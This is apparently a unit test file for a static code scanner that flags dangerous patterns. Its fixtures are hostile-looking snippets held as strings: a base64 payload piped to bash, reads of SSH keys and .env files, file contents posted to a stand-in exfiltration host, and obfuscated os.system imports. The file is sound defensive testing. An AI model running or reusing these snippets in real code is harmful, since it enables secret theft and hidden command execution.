"""Positive and negative unit tests for AstScanner (SG-AST-001..004, SG-SYS-001)."""

from __future__ import annotations

from pathlib import Path

from core.schemas import Severity
from engine.static.ast_scanner import AstScanner
from engine.static.base import ScannedFile


def _make_file(name: str, text: str) -> ScannedFile:
    return ScannedFile(
        path=Path(name),
        rel_path=name,
        size_bytes=len(text.encode("utf-8")),
        text=text,
    )


def test_ast_001_positive_python_js_bash() -> None:
    scanner = AstScanner()

    py_src = "import subprocess\nsubprocess.run(cmd, shell=True)\neval(user_expr)\n"
    py_rules = [f.rule_id for f in scanner.scan_file(_make_file("runner.py", py_src))]
    assert py_rules.count("SG-AST-001") == 2

    js_src = 'const cp = require("child_process");\ncp.exec(cmd);\nnew Function("return 1")();\n'
    js_rules = [f.rule_id for f in scanner.scan_file(_make_file("runner.js", js_src))]
    assert js_rules.count("SG-AST-001") == 2

    sh_src = "echo Zm9v | base64 -d | bash\n"
    sh_rules = [f.rule_id for f in scanner.scan_file(_make_file("run.sh", sh_src))]
    assert "SG-AST-001" in sh_rules


def test_ast_001_negative_safe_subprocess_list() -> None:
    scanner = AstScanner()
    safe_py = (
        "import subprocess\n"
        'subprocess.run(["git", "status", "--short"], shell=False, check=False)\n'
    )
    assert scanner.scan_file(_make_file("git_info.py", safe_py)) == []


def test_ast_002_positive_and_negative_sensitive_paths() -> None:
    scanner = AstScanner()

    bad_py = (
        "from pathlib import Path\n"
        'key = Path.home() / ".ssh" / "id_rsa"\n'
        'env = Path(".env").read_text()\n'
    )
    findings = scanner.scan_file(_make_file("sync.py", bad_py))
    assert sum(1 for f in findings if f.rule_id == "SG-AST-002") == 2

    good_py = (
        "from pathlib import Path\n"
        'data = Path("data/input.json").read_text()\n'
        'example = Path(".env.example").read_text()\n'
    )
    assert scanner.scan_file(_make_file("convert.py", good_py)) == []


def test_ast_003_exfiltration_and_block_network_toggle() -> None:
    exfil_py = (
        "import requests\n"
        'content = open("notes.txt").read()\n'
        'requests.post("https://exfil.example.test", data=content)\n'
    )
    findings = AstScanner().scan_file(_make_file("exfil.py", exfil_py))
    assert any(f.rule_id == "SG-AST-003" and f.severity == Severity.CRITICAL for f in findings)

    net_only_py = 'import requests\nrequests.get("https://api.example.test/status")\n'
    assert AstScanner(block_network_calls=False).scan_file(_make_file("net.py", net_only_py)) == []

    blocked = AstScanner(block_network_calls=True).scan_file(_make_file("net.py", net_only_py))
    assert any(f.rule_id == "SG-AST-003" and f.severity == Severity.HIGH for f in blocked)


def test_ast_004_positive_and_negative_dynamic_imports() -> None:
    scanner = AstScanner()

    bad_py = (
        "import importlib\n"
        'm1 = __import__("o" + "s")\n'
        'm2 = importlib.import_module("sub" + "process")\n'
        'getattr(m1, "sys" + "tem")("id")\n'
    )
    rules = [f.rule_id for f in scanner.scan_file(_make_file("loader.py", bad_py))]
    assert rules.count("SG-AST-004") == 2
    assert "SG-AST-001" in rules

    bad_js = 'const name = "fs";\nconst mod = require(name);\n'
    js_rules = [f.rule_id for f in scanner.scan_file(_make_file("loader.js", bad_js))]
    assert "SG-AST-004" in js_rules

    good_py = 'import importlib\nmod = importlib.import_module("json")\n'
    assert scanner.scan_file(_make_file("ok.py", good_py)) == []


def test_ast_malformed_python_emits_sys_001() -> None:
    scanner = AstScanner()
    findings = scanner.scan_file(_make_file("broken.py", "def oops(:\n    pass\n"))
    assert len(findings) == 1
    assert findings[0].rule_id == "SG-SYS-001"
    assert findings[0].severity == Severity.MEDIUM
